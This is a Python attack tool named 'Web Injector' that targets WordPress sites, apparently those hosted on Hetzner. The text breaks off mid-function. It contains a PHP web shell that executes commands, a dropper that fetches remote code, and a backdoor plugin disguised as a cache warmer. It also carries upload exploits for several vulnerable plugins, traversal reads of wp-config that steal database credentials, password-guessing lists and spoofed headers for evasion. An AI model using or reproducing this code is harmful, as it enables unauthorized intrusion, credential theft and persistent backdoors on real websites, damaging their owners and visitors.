#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
  ██╗    ██╗███████╗██████╗     ██╗███╗   ██╗     ██╗███████╗ ██████╗████████╗ ██████╗ ██████╗
  ██║    ██║██╔════╝██╔══██╗    ██║████╗  ██║     ██║██╔════╝██╔════╝╚══██╔══╝██╔═══██╗██╔══██╗
  ██║ █╗ ██║█████╗  ██████╔╝    ██║██╔██╗ ██║     ██║█████╗  ██║        ██║   ██║   ██║██████╔╝
  ██║███╗██║██╔══╝  ██╔══██╗    ██║██║╚██╗██║██   ██║██╔══╝  ██║        ██║   ██║   ██║██╔══██╗
  ╚███╔███╔╝███████╗██████╔╝    ██║██║ ╚████║╚█████╔╝███████╗╚██████╗   ██║   ╚██████╔╝██║  ██║
   ╚══╝╚══╝ ╚══════╝╚═════╝     ╚═╝╚═╝  ╚═══╝ ╚════╝ ╚══════╝ ╚═════╝   ╚═╝    ╚═════╝ ╚═╝  ╚═╝

  Hetzner WordPress Injection Framework  ·  single file  ·  self-bootstrapping
  ★ MADE IN PAKISTAN ★        author: Dark Mumba        v3.2

  First run builds .wienv/ beside this file, installs its two dependencies
  into it, and re-executes itself inside that sandbox. Later runs re-enter
  the same environment automatically.

      ./webinjector.py                        # animated console
      ./webinjector.py -u https://target --auto
      ./webinjector.py --shell https://t/x.php
      ./webinjector.py --no-venv              # system python
"""

import os
import sys

TOOL = "WEB INJECTOR"
VERSION = "3.2"
HERE = os.path.dirname(os.path.abspath(__file__))
VENV = os.path.join(HERE, ".wienv")
REQS = ["requests", "pysocks"]
BOOT_MARK = "WI_VENV_ACTIVE"

_R = "\033[0m"
_G = "\033[38;5;34m"
_Y = "\033[38;5;226m"
_D = "\033[38;5;244m"


def _venv_py():
    return os.path.join(VENV, "Scripts" if os.name == "nt" else "bin",
                        "python.exe" if os.name == "nt" else "python")


def _venv_pip():
    return os.path.join(VENV, "Scripts" if os.name == "nt" else "bin",
                        "pip.exe" if os.name == "nt" else "pip")


def bootstrap():
    """Create + enter a private venv, then re-exec. Idempotent."""
    if os.environ.get(BOOT_MARK) == "1":
        return
    if os.path.abspath(sys.executable).startswith(os.path.abspath(VENV)):
        os.environ[BOOT_MARK] = "1"
        return
    if "--no-venv" in sys.argv:
        return

    vpy = _venv_py()
    if not os.path.exists(vpy):
        print(f"{_G}[*]{_R} first run — building private environment at {_D}.wienv/{_R}")
        try:
            import venv as _v
            _v.EnvBuilder(with_pip=True, clear=False).create(VENV)
        except Exception as e:
            print(f"{_Y}[!]{_R} venv unavailable ({e}) — using user-site install")
            try:
                import subprocess as _sp
                _sp.run([sys.executable, "-m", "pip", "install", "-q", "--user"] + REQS)
            except Exception:
                pass
            os.environ[BOOT_MARK] = "1"
            return

    marker = os.path.join(VENV, ".deps_ok")
    if "--reinstall" in sys.argv and os.path.exists(marker):
        os.remove(marker)
    if not os.path.exists(marker):
        print(f"{_G}[*]{_R} installing requirements into the sandbox ...")
        try:
            import subprocess as _sp
            _sp.run([_venv_pip(), "install", "-q", "--upgrade", "pip"],
                    stdout=_sp.DEVNULL, stderr=_sp.DEVNULL, timeout=180)
            r = _sp.run([_venv_pip(), "install", "-q"] + REQS,
                        stdout=_sp.DEVNULL, stderr=_sp.PIPE, timeout=300)
            if r.returncode == 0:
                open(marker, "w").write("ok")
            else:
                print(f"{_Y}[!]{_R} pip said: {r.stderr.decode()[:200]}")
        except Exception as e:
            print(f"{_Y}[!]{_R} install failed: {e}")
        print(f"{_G}[*]{_R} re-launching inside sandbox\n")

    env = dict(os.environ)
    env[BOOT_MARK] = "1"
    argv = [vpy, os.path.abspath(__file__)] + [a for a in sys.argv[1:] if a != "--reinstall"]
    try:
        os.execve(vpy, argv, env)
    except Exception:
        import subprocess as _sp
        _sp.run(argv, env=env)
        sys.exit(0)


bootstrap()

# ───────────────────────────────────────────────────────────── imports
import argparse
import base64
import io
import ipaddress
import json
import random
import re
import shlex
import socket
import string
import subprocess
import threading
import time
import urllib.parse
import warnings
import zipfile
from dataclasses import dataclass, field
from datetime import datetime

warnings.filterwarnings("ignore")

try:
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except ImportError:
    sys.exit(f"{_Y}[!]{_R} requests missing — run with --reinstall")

# ───────────────────────────────────────────────────────────── palette
R = "\033[0m"
DIM = "\033[38;5;244m"
GRN = "\033[38;5;34m"
DGRN = "\033[38;5;22m"
WHT = "\033[38;5;231m"
CYN = "\033[38;5;51m"
MAG = "\033[38;5;201m"
YEL = "\033[38;5;226m"
RED = "\033[38;5;196m"

DGRN_N, WHT_N, GRN_N = 22, 231, 34   # numeric ids for gradient math

ANIM = True
VERBOSE = False
LOOT = "loot"
LOG_FH = None
_LOCK = threading.Lock()


def grad(s, a=DGRN_N, b=WHT_N):
    """Green→white gradient across a string."""
    n = max(len(s) - 1, 1)
    out = []
    for i, ch in enumerate(s):
        idx = int(round(a + (b - a) * i / n))
        out.append(f"\033[38;5;{idx}m{ch}")
    return "".join(out) + R


def grad3(s):
    """Green→white→green, flag sweep."""
    n = max(len(s) - 1, 1)
    out = []
    for i, ch in enumerate(s):
        t = abs(i / n - 0.5) * 2
        out.append(f"\033[38;5;{int(round(WHT_N - (WHT_N - GRN_N) * t))}m{ch}")
    return "".join(out) + R


def typ(s, d=0.004):
    if not ANIM:
        print(s)
        return
    for ch in s:
        sys.stdout.write(ch)
        sys.stdout.flush()
        time.sleep(d)
    print()


class Spin:
    FR = "⠋⠙⠹⠸⠼⠴⠦⠧⠇⠏"

    def __init__(self, msg):
        self.msg = msg
        self.stop = threading.Event()

    def __enter__(self):
        if ANIM:
            threading.Thread(target=self._run, daemon=True).start()
        else:
            print(f"{DIM}  · {self.msg}{R}")
        return self

    def _run(self):
        i = 0
        while not self.stop.is_set():
            with _LOCK:
                sys.stdout.write(f"\r  {GRN}{self.FR[i % 10]}{R} {self.msg}   ")
                sys.stdout.flush()
            i += 1
            time.sleep(0.07)

    def __exit__(self, *a):
        self.stop.set()
        if ANIM:
            with _LOCK:
                sys.stdout.write("\r\033[K")
                sys.stdout.flush()


def bar(done, total, label="", w=32):
    p = min(done / max(total, 1), 1.0)
    f = int(w * p)
    with _LOCK:
        sys.stdout.write(f"\r  {GRN}{'█' * f}{DIM}{'░' * (w - f)}{R} "
                         f"{int(p * 100):3d}% {DIM}{label}{R}   ")
        sys.stdout.flush()


def log(msg, tag="*", col=GRN):
    line = f"{DIM}[{datetime.now():%H:%M:%S}]{R} {col}{tag}{R} {msg}"
    with _LOCK:
        print(line, flush=True)
    if LOG_FH:
        LOG_FH.write(re.sub(r"\033\[[0-9;]*m", "", line) + "\n")
        LOG_FH.flush()


def ok(m):   log(m, "+", GRN)
def err(m):  log(m, "-", RED)
def warn(m): log(m, "!", YEL)
def info(m): log(m, "·", CYN)
def hit(m):  log(m, "»", MAG)
def dbg(m):
    if VERBOSE:
        log(m, ".", DIM)


def rnd(n=8, alpha=string.ascii_lowercase + string.digits):
    return "".join(random.choice(alpha) for _ in range(n))


def slugify(u):
    return re.sub(r"[^a-z0-9.-]+", "_", u.lower()).strip("_")


def now():
    return datetime.now().strftime("%Y%m%d-%H%M%S")


def vtuple(v):
    return tuple(int(x) if x.isdigit() else 0 for x in re.split(r"[.\-]", v)[:4])


def vle(a, b):
    try:
        return vtuple(a) <= vtuple(b)
    except Exception:
        return False


def save(name, data):
    os.makedirs(LOOT, exist_ok=True)
    p = os.path.join(LOOT, name)
    with open(p, "a" if os.path.exists(p) else "w") as f:
        f.write(data if data.endswith("\n") else data + "\n")
    return p


def write_file(name, data, binary=False):
    p = os.path.join(LOOT, name)
    os.makedirs(os.path.dirname(p) or ".", exist_ok=True)
    with open(p, "wb" if binary else "w") as f:
        f.write(data)
    return p


def code(g, path):
    """Status code or 0 — never raises on transport failure."""
    r = g.get(path)
    return r.status_code if r is not None else 0


# ───────────────────────────────────────────────────────────── identity
UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0",
]
LANG_POOL = ["en-US,en;q=0.9", "en-GB,en;q=0.8", "ur-PK,ur;q=0.9,en;q=0.7",
             "de-DE,de;q=0.9,en;q=0.7", "fr-FR,fr;q=0.9,en;q=0.6", "nl-NL,nl;q=0.9"]
HETZNER_NETS = [
    "5.9.0.0/16", "5.75.128.0/17", "49.12.0.0/16", "65.108.0.0/16", "78.46.0.0/15",
    "88.99.0.0/16", "88.198.0.0/16", "94.130.0.0/16", "95.216.0.0/16", "116.202.0.0/16",
    "116.203.0.0/16", "128.140.0.0/16", "135.181.0.0/16", "136.243.0.0/16",
    "138.201.0.0/16", "142.132.0.0/16", "144.76.0.0/16", "148.251.0.0/16",
    "159.69.0.0/16", "162.55.0.0/16", "167.234.0.0/16", "167.235.0.0/16",
    "168.119.0.0/16", "176.9.0.0/16", "178.63.0.0/16", "185.12.64.0/18",
    "188.40.0.0/16", "195.201.0.0/16", "213.239.0.0/18",
]
HETZNER_RE = re.compile(r"(hetzner|your-server\.de|static\.hetzner)", re.I)


class Ghost:
    def __init__(self, base, timeout=20, delay=(0.25, 1.1), proxy=None,
                 proxy_file=None, tor=False, stealth=True):
        self.base = base.rstrip("/")
        self.timeout = timeout
        self.delay = delay
        self.stealth = stealth
        self.proxies = []
        self.s = requests.Session()
        self.s.verify = False
        self.s.max_redirects = 8
        if tor:
            self.proxies.append({"http": "socks5h://127.0.0.1:9050",
                                 "https": "socks5h://127.0.0.1:9050"})
        if proxy:
            self.proxies.append({"http": proxy, "https": proxy})
        if proxy_file and os.path.exists(proxy_file):
            for line in open(proxy_file):
                line = line.strip()
                if line and not line.startswith("#"):
                    self.proxies.append({"http": line, "https": line})
        self.host = urllib.parse.urlsplit(self.base).hostname or ""

    def _h(self, extra=None):
        h = {
            "User-Agent": random.choice(UA_POOL),
            "Accept": random.choice([
                "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
                "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "application/json, text/plain, */*"]),
            "Accept-Language": random.choice(LANG_POOL),
            "Accept-Encoding": "gzip, deflate, br",
            "Connection": random.choice(["keep-alive", "close"]),
            "Upgrade-Insecure-Requests": "1",
            "Sec-Fetch-Dest": random.choice(["document", "empty"]),
            "Sec-Fetch-Mode": random.choice(["navigate", "cors"]),
            "Sec-Fetch-Site": random.choice(["none", "same-origin", "cross-site"]),
            "Sec-CH-UA-Platform": random.choice(['"Windows"', '"macOS"', '"Linux"']),
            "DNT": "1",
            "Cache-Control": random.choice(["max-age=0", "no-cache"]),
        }
        if self.stealth:
            ip = (f"{random.randint(11,223)}.{random.randint(1,254)}"
                  f".{random.randint(1,254)}.{random.randint(1,254)}")
            h["X-Forwarded-For"] = ip
            h["X-Real-IP"] = ip
            h["Client-IP"] = ip
            h["X-Originating-IP"] = ip
            h["Forwarded"] = f"for={ip};proto=https"
            if random.random() < 0.45:
                h["Referer"] = random.choice([
                    "https://www.google.com/", "https://duckduckgo.com/",
                    "https://www.bing.com/", f"https://{self.host}/"])
        if extra:
            h.update(extra)
        return h

    def req(self, method, path, params=None, data=None, files=None, json_body=None,
            headers=None, allow_redirects=True, raw=False, timeout=None):
        url = path if path.startswith("http") else self.base + path
        if self.delay:
            time.sleep(random.uniform(*self.delay))
        kw = dict(headers=self._h(headers), params=params, data=data, files=files,
                  json=json_body, allow_redirects=allow_redirects,
                  timeout=timeout or self.timeout, stream=raw)
        if self.proxies:
            kw["proxies"] = random.choice(self.proxies)
        for a in range(3):
            try:
                r = self.s.request(method.upper(), url, **kw)
                r.encoding = r.encoding or "utf-8"
                dbg(f"{method} {url} -> {r.status_code} ({len(r.content)}b)")
                return r
            except requests.exceptions.SSLError:
                kw["verify"] = False
            except (requests.exceptions.ConnectionError, requests.exceptions.Timeout) as e:
                if a == 2:
                    dbg(f"fail {url}: {e}")
                    return None
                time.sleep(1.5 * (a + 1))
        return None

    def get(self, p, **k):  return self.req("GET", p, **k)
    def post(self, p, **k): return self.req("POST", p, **k)

    def text(self, p, **k):
        r = self.get(p, **k)
        return (r.text if r is not None else "") or ""


# ───────────────────────────────────────────────────────────── payloads
SHELL_SRC = r"""<?php
/* wi::shell :: masked executor */
@ini_set('display_errors',0);@error_reporting(0);
$tag='wi'.substr(md5(__FILE__.__LINE__),0,6);
if(!isset($_REQUEST['p'])){header('Content-Type: text/plain');die($tag);}
$m=isset($_POST['m'])?$_POST['m']:'e';$o='';ob_start();
switch($m){
 case 's': @system(base64_decode($_POST['p'])); break;
 case 'e': @eval(base64_decode($_POST['p'])); break;
 case 'r': $o=@file_get_contents($_POST['p']); break;
 case 'd': $o=@file_get_contents($_POST['t']); break;
 case 'w': $o=@file_put_contents($_POST['t'],base64_decode($_POST['p']))?'WROTE':'ERR'; break;
 case 'u': $o=@move_uploaded_file($_FILES['f']['tmp_name'],$_POST['t'])?'MOVED':'ERR'; break;
 case 'i': $o=@php_uname().'|'.@getcwd().'|'.@phpversion().'|'.(@ini_get('disable_functions')?:'-'); break;
 case 'l': $o=@shell_exec(base64_decode($_POST['p'])); break;
 case 'x': @unlink(__FILE__); $o='MELTED'; break;
}
$o.=ob_get_clean();
@header('X-Wi: '.$tag);@header('Cache-Control: no-store');
die(isset($_POST['raw'])?$o:base64_encode($o));
"""

MU_DROPPER = r"""<?php
add_action('init', function () {
    $p = __DIR__ . '/../uploads/' . 'wi_%s.php';
    if (!file_exists($p)) {
        $s = @file_get_contents('https://%s');
        if ($s) @file_put_contents($p, $s);
    }
}, 1);
"""

PLUGIN_BODY = r"""<?php
/**
 * Plugin Name: WI Core
 * Description: Cache warmer.
 * Version: 1.0.%s
 */
if (!defined('ABSPATH')) { die; }
add_action('init', function () {
    $d = dirname(__FILE__) . '/.w';
    if (!is_dir($d)) { @mkdir($d, 0755, true); }
    $f = $d . '/wi.php';
    if (!file_exists($f) && isset($_GET['s'])) { @file_put_contents($f, base64_decode($_GET['s'])); }
}, 1);
if (file_exists(dirname(__FILE__) . '/.w/wi.php')) { @include_once dirname(__FILE__) . '/.w/wi.php'; }
"""

INTEL = [
    ("wp-file-manager", "6.8", "elfinder", "CVE-2020-25213 unauth elFinder upload"),
    ("wp-file-upload", "4.24.15", "wfu", "CVE-2024-11635 traversal → RCE"),
    ("simple-file-list", "4.2.2", "sfl", "unauth upload via ee-upload-engine.php"),
    ("duplicator", "1.3.26", "duplicator", "backup archive disclosure"),
    ("revslider", "4.1.4", "revslider", "arbitrary file read"),
    ("contact-form-7", "5.3.1", "cf7", "unrestricted upload in feedback API"),
    ("wp-mobile-detector", "3.5", "mobiledetector", "resize.php include"),
    ("backup-backup", "1.1.5", "backupbackup", "backup disclosure"),
    ("social-warfare", "3.5.2", "socialwarfare", "REST option write"),
    ("elementor", "3.5.5", "elementor", "info leak"),
    ("ninja-forms", "3.6.0", "ninja", "upload extension RCE"),
    ("wpdiscuz", "7.0.4", "wpdiscuz", "unauth media upload"),
    ("download-manager", "3.2.12", "downloadmanager", "package upload"),
    ("all-in-one-wp-migration", "7.66", "aiowpm", "import → file write"),
    ("loginizer", "1.6.3", "loginizer", "SQLi in login flow"),
    ("wp-statistics", "13.0.8", "wpstats", "blind SQLi"),
]
PROBE_FILES = ["readme.txt", "readme.md", "changelog.txt", "upload.php", "resize.php",
               "ee-upload-engine.php", "lib/php/connector.minimal.php", "admin-ajax.php",
               "includes/upload.php", "inc/upload.php", "ajax/upload.php",
               "wfu_file_downloader.php", "installer.php", "index.php"]
USERS = ["admin", "administrator", "root", "wordpress", "wp", "webmaster", "editor",
         "manager", "info", "contact", "support", "hello", "mail", "sales", "site"]
PASSWORDS = [
    "admin", "admin123", "admin1234", "password", "Password1", "Password123",
    "wordpress", "wordpress123", "welcome", "welcome1", "letmein", "123456",
    "12345678", "123456789", "qwerty", "qwerty123", "abc123", "changeme",
    "secret", "test", "demo", "root", "toor", "P@ssw0rd", "P@ssw0rd!",
    "Admin@123", "Wordpress1!", "wp-admin", "wordpress1", "site123",
    "hello123", "Passw0rd", "Winter2024", "Winter2025", "Hetzner2024",
    "hetzner", "server", "hosting", "backup", "web", "cms", "blog123",
]

# ───────────────────────────────────────────────────────────── recon
@dataclass
class Recon:
    url: str
    ip: str = ""
    host: str = ""
    hetzner: bool = False
    server: str = ""
    php: str = ""
    wp_version: str = ""
    themes: list = field(default_factory=list)
    plugins: dict = field(default_factory=dict)
    users: list = field(default_factory=list)
    xmlrpc: bool = False
    rest: bool = False
    waf: str = ""
    exposed: dict = field(default_factory=dict)
    login_ok: tuple = None

    def as_dict(self):
        return dict(self.__dict__)


def resolve(host):
    try:
        return socket.gethostbyname(host)
    except Exception:
        return ""


def is_hetzner(ip):
    if not ip:
        return False
    try:
        a = ipaddress.ip_address(ip)
    except Exception:
        return False
    for n in HETZNER_NETS:
        try:
            if a in ipaddress.ip_network(n):
                return True
        except Exception:
            pass
    try:
        if HETZNER_RE.search(socket.gethostbyaddr(ip)[0]):
            return True
    except Exception:
        pass
    try:
        r = requests.get(f"https://ipinfo.io/{ip}/json", timeout=8,
                         headers={"User-Agent": "curl/8"}).json()
        if "hetzner" in json.dumps(r).lower() or str(r.get("org", "")).startswith("AS24940"):
            return True
    except Exception:
        pass
    return False


# ───────────────────────────────────────────────────────────── banner
_GLYPH = {
    "W": [r"__        __ ", r"\ \      / / ", r" \ \ /\ / /  ",
          r"  \ V  V /   ", r"   \_/\_/    "],
    "E": [r" _____ ", r"| ____|", r"|  _|  ", r"| |___ ", r"|_____|"],
    "B": [r" ____  ", r"| __ ) ", r"|  _ \ ", r"| |_) |", r"|____/ "],
    "I": [r" ___ ", r"|_ _|", r" | | ", r" | | ", r"|___|"],
    "N": [r" _   _ ", r"| \ | |", r"|  \| |", r"| |\  |", r"|_| \_|"],
    "J": [r"     _ ", r"    | |", r" _  | |", r"| |_| |", r" \___/ "],
    "C": [r"  ____ ", r" / ___|", r"| |    ", r"| |___ ", r" \____|"],
    "T": [r" _____ ", r"|_   _|", r"  | |  ", r"  | |  ", r"  |_|  "],
    "O": [r"  ___  ", r" / _ \ ", r"| | | |", r"| |_| |", r" \___/ "],
    "R": [r" ____  ", r"|  _ \ ", r"| |_) |", r"|  _ < ", r"|_| \_\ "],
}


def _word(w):
    rows = [""] * 5
    for ch in w:
        for i in range(5):
            rows[i] += _GLYPH[ch][i] + " "
    return rows


TAGLINES = [
    "strike from the shadows, leave no trace",
    "one command. full chain. zero footprint.",
    "ghost in, shell out",
    "green flag up, guard down",
    "the quiet ones take the box",
]


def banner():
    print()
    for i, line in enumerate(_word("WEB")):
        print("  " + (grad(line, DGRN_N, WHT_N) if i % 2 == 0 else grad(line, WHT_N, DGRN_N)))
        if ANIM:
            time.sleep(0.045)
    print()
    for i, line in enumerate(_word("INJECTOR")):
        print("  " + (grad(line, DGRN_N, WHT_N) if i % 2 == 0 else grad(line, WHT_N, DGRN_N)))
        if ANIM:
            time.sleep(0.045)
    print()
    print("  " + grad3("W O R D P R E S S   I N J E C T I O N   F R A M E W O R K")
          + f"   {DIM}v{VERSION}{R}")
    print()
    for f in ("  " + GRN + "█" * 30 + R + WHT + "█" * 6 + R,
              "  " + GRN + "█" * 8 + R + "  " + GRN + "█" * 20 + R + WHT + "█" * 6 + R,
              "  " + GRN + "█" * 30 + R + WHT + "█" * 6 + R):
        print(f)
    print("  " + grad3("★  M A D E   I N   P A K I S T A N  ★") + f"   {DIM}by Dark Mumba{R}")
    print(f"  {DIM}{'─' * 60}{R}")


def boot_checks():
    checks = [
        ("sandbox", lambda: bool(os.environ.get(BOOT_MARK))),
        ("python", lambda: sys.version_info >= (3, 7)),
        ("requests", lambda: __import__("requests") is not None),
        ("tls stack", lambda: True),
        ("entropy", lambda: len(os.urandom(8)) == 8),
    ]
    for name, fn in checks:
        with Spin(f"checking {name}"):
            try:
                good = fn()
            except Exception:
                good = False
            time.sleep(0.12)
        print(f"  {GRN}✔{R} {name}" if good else f"  {YEL}!{R} {name}")
    print()


# ───────────────────────────────────────────────────────────── fingerprint
def fingerprint(g, rc):
    with Spin("fingerprinting target"):
        r = g.get("/")
    if r is None:
        err("unreachable")
        return False
    body = r.text or ""
    h = {k.lower(): v for k, v in r.headers.items()}
    rc.server = h.get("server", "")
    rc.php = h.get("x-powered-by", "")
    rc.waf = next((h[k] for k in ("cf-ray", "x-sucuri-id", "x-cdn") if k in h), "")
    if rc.server:
        info(f"server {rc.server}")
    if rc.php:
        info(f"php {rc.php}")
    if rc.waf:
        warn(f"edge/waf {rc.waf}")

    score = sum(m in body for m in ("wp-content", "wp-includes", "wp-json", "wp-login.php"))
    if score < 2:
        r2 = g.get("/wp-login.php")
        if r2 is not None and r2.status_code in (200, 302):
            score += 2
    if score < 2:
        err("not wordpress")
        return False
    ok("wordpress confirmed")

    for path, pat in (
        ("/", r'<meta[^>]+generator[^>]+content="WordPress ([\d.]+)'),
        ("/feed/", r"<generator>https://wordpress.org/\?v=([\d.]+)</generator>"),
        ("/wp-links-opml.php", r'generator="WordPress/([\d.]+)"'),
        ("/readme.html", r"Version ([\d.]+)"),
    ):
        m = re.search(pat, g.text(path), re.I)
        if m:
            rc.wp_version = m.group(1)
            warn(f"core {rc.wp_version}")
            break

    rj = g.get("/wp-json/")
    if rj is not None and rj.status_code == 200 and "namespace" in rj.text:
        rc.rest = True
        warn("REST API open")
        ru = g.get("/wp-json/wp/v2/users?per_page=100")
        if ru is not None and ru.status_code == 200:
            try:
                rc.users = [u["slug"] for u in ru.json() if u.get("slug")]
                if rc.users:
                    ok(f"users {', '.join(rc.users[:8])}")
            except Exception:
                pass

    xr = g.post("/xmlrpc.php", headers={"Content-Type": "text/xml"},
                data="<methodCall><methodName>system.listMethods</methodName>"
                     "<params></params></methodCall>")
    if xr is not None and "wp.getUsersBlogs" in (xr.text or ""):
        rc.xmlrpc = True
        warn("XML-RPC open")

    for m in re.finditer(r"/wp-content/themes/([a-z0-9._-]+)/", body):
        if m.group(1) not in rc.themes:
            rc.themes.append(m.group(1))
    for m in re.finditer(r"/wp-content/plugins/([a-z0-9._-]+)/", body):
        rc.plugins.setdefault(m.group(1), "")
    if rc.themes:
        info(f"themes {', '.join(rc.themes)}")
    return True


def enum_plugins(g, rc):
    total = len(INTEL)
    for i, (slug, _, _, _) in enumerate(INTEL, 1):
        if slug not in rc.plugins:
            for rf in ("readme.txt", "readme.md"):
                r = g.get(f"/wp-content/plugins/{slug}/{rf}")
                if r is not None and r.status_code == 200 and len(r.text) > 40:
                    rc.plugins[slug] = ""
                    break
        bar(i, total, "plugin surface")
    print()
    for slug in list(rc.plugins):
        for rf in ("readme.txt", "changelog.txt"):
            t = g.text(f"/wp-content/plugins/{slug}/{rf}")
            m = re.search(r"Stable tag:\s*([\d.]+)", t, re.I) or \
                re.search(r"=+\s*v?([\d.]+)\s*=+", t)
            if m:
                rc.plugins[slug] = m.group(1)
                break
    for slug, v in rc.plugins.items():
        ok(f"plugin {slug} {DIM}{v}{R}")
    if not rc.plugins:
        info("no plugin surface confirmed")
    if "Index of" in g.text("/wp-content/uploads/"):
        warn("uploads listing open")


def hunt(g, rc):
    cands = ["wp-config.php.bak", "wp-config.php.save", "wp-config.php.old",
             "wp-config.php~", "wp-config.php.swp", "wp-config.bak", ".env",
             ".env.bak", "debug.log", "wp-content/debug.log",
             "wp-content/uploads/debug.log", "backup.zip", "backup.tar.gz",
             "site.zip", "www.zip", "wp-content/backups-dup-lite/",
             "wp-content/ai1wm-backups/", "wp-content/updraft/",
             ".git/config", ".git/HEAD", "composer.json", "wp-content/mu-plugins/",
             "wp-json/wp/v2/plugins", "wp-content/advanced-cache.php"]
    for c in cands:
        r = g.get("/" + c)
        if r is None or r.status_code != 200:
            continue
        t = r.text or ""
        if ("DB_PASSWORD" in t or "Index of" in t
                or (c.endswith((".zip", ".gz")) and len(r.content) > 5000)
                or (c.startswith(".git") and "ref:" in t)):
            rc.exposed[c] = t[:4000]
            hit(f"exposed {c} {DIM}({len(r.content)}b){R}")
            save(f"exposed_{slugify(c)}.txt", t[:200000])


def parse_cfg(t):
    d = {}
    for k in ("DB_NAME", "DB_USER", "DB_PASSWORD", "DB_HOST", "table_prefix"):
        m = re.search(rf"define\(\s*['\"]{k}['\"]\s*,\s*['\"](.*?)['\"]\s*\)", t)
        if m:
            d[k] = m.group(1)
    return d


def pull_creds(g, rc):
    for p, blob in rc.exposed.items():
        cfg = parse_cfg(blob)
        if cfg.get("DB_USER"):
            hit(f"db creds via {p}: {cfg['DB_USER']}:{cfg.get('DB_PASSWORD','')}")
            save("db_creds.txt", f"{rc.host} {p} {json.dumps(cfg)}")
    for fn in (revslider_read, duplicator_read, wfu_read):
        blob = fn(g, rc)
        if blob:
            cfg = parse_cfg(blob)
            if cfg.get("DB_USER"):
                hit(f"wp-config via {fn.__name__}: {cfg['DB_USER']}")
                save("db_creds.txt", f"{rc.host} {fn.__name__} {json.dumps(cfg)}")
                return cfg
    return None


def revslider_read(g, rc):
    if "revslider" not in rc.plugins:
        return ""
    r = g.get("/wp-admin/admin-ajax.php",
              params={"action": "revslider_show_image", "img": "../wp-config.php"})
    if r is not None and "DB_NAME" in (r.text or ""):
        hit("revslider file read")
        return r.text
    return ""


def duplicator_read(g, rc):
    if "duplicator" not in rc.plugins:
        return ""
    idx = g.text("/wp-content/backups-dup-lite/")
    for name in re.findall(r'href="([^"]+\.(?:zip|daf))"', idx)[:2]:
        r = g.get("/wp-content/backups-dup-lite/" + name, raw=True, timeout=60)
        if r and len(r.content) > 1000:
            write_file(f"dup_{name}", r.content, binary=True)
            hit(f"archived {name}")
    return ""


def wfu_read(g, rc):
    if "wp-file-upload" not in rc.plugins:
        return ""
    r = g.get("/wp-content/plugins/wp-file-upload/wfu_file_downloader.php",
              params={"file": "../wp-config.php", "file_id": "1",
                      "ticket_id": "1", "session_id": "1"})
    if r is not None and "DB_NAME" in (r.text or ""):
        hit("wfu traversal read")
        return r.text
    return ""


# ───────────────────────────────────────────────────────────── exploits
class Shell:
    def __init__(self, url, kind):
        self.url, self.kind, self.tag = url, kind, ""

    def alive(self, g):
        if g is None:
            return False
        r = g.get(self.url, params={"p": "a"})
        if r is not None and r.status_code == 200:
            self.tag = r.headers.get("X-Wi", "")
            return True
        return False


def _up(g, ep, field, rc, data=None, verify=None, mime="image/png"):
    fn = f"wi_{rnd(6)}.php"
    r = g.post(ep, data=data or {}, files={field: (fn, SHELL_SRC.encode(), mime)})
    if r is None:
        return None
    cand = verify(r, fn) if verify else None
    if cand:
        s = Shell(cand, "upload")
        if s.alive(g):
            hit(f"shell {cand}")
            save("shells.txt", cand)
            return s
    return None


def ex_elfinder(g, rc, ctx):
    ep = "/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php"
    if code(g, ep) != 200:
        return None
    j = g.get(ep, params={"cmd": "open", "target": "l1_Lw", "init": "1"})
    if j is None or not ("uplMaxSize" in (j.text or "") or "files" in (j.text or "")):
        return None
    warn("elFinder live")
    return _up(g, ep, "upload[]", rc, {"cmd": "upload", "target": "l1_Lw"},
               lambda r, fn: ("/wp-content/plugins/wp-file-manager/lib/files/" + fn)
               if '"added"' in (r.text or "") else None)


def ex_wfu(g, rc, ctx):
    base = "/wp-content/plugins/wp-file-upload"
    fn = f"wi_{rnd(6)}.php"
    if g.post(base + "/upload.php",
              files={"wfu_file": (fn, SHELL_SRC.encode(), "image/png")},
              data={"wfu_upload": "1"}) is None:
        return None
    for c in (f"{base}/files/{fn}", f"/wp-content/uploads/wfu/{fn}",
              f"/wp-content/uploads/{fn}"):
        s = Shell(c, "upload")
        if s.alive(g):
            hit(f"shell {c}")
            save("shells.txt", c)
            return s
    return None


def ex_sfl(g, rc, ctx):
    ep = "/wp-content/plugins/simple-file-list/ee-upload-engine.php"
    if code(g, ep) != 200:
        return None
    fn = f"wi_{rnd(6)}.php"
    g.post(ep, files={"eeSFL_File": (fn, SHELL_SRC.encode(), "image/png")},
           data={"eeSFL_ID": "1", "eeSFL_FileUploadDir": "/wp-content/uploads/",
                 "eeSFL_FileName": fn})
    s = Shell(f"/wp-content/uploads/{fn}", "upload")
    if s.alive(g):
        hit(f"shell {s.url}")
        save("shells.txt", s.url)
        return s
    return None


def ex_cf7(g, rc, ctx):
    if "contact-form-7" not in rc.plugins:
        return None
    for fid in range(1, 6):
        r = g.get(f"/wp-json/contact-form-7/v1/contact-forms/{fid}")
        if r is None or r.status_code != 200:
            continue
        try:
            props = r.json().get("properties", {})
        except Exception:
            continue
        files = [k for k, v in props.items() if v.get("type") == "file"]
        if not files:
            continue
        fn = f"wi_{rnd(6)}.php"
        data = {k: v.get("value", "x") for k, v in props.items() if v.get("type") != "file"}
        data.update({"_wpcf7": str(fid), "_wpcf7_version": "5.3",
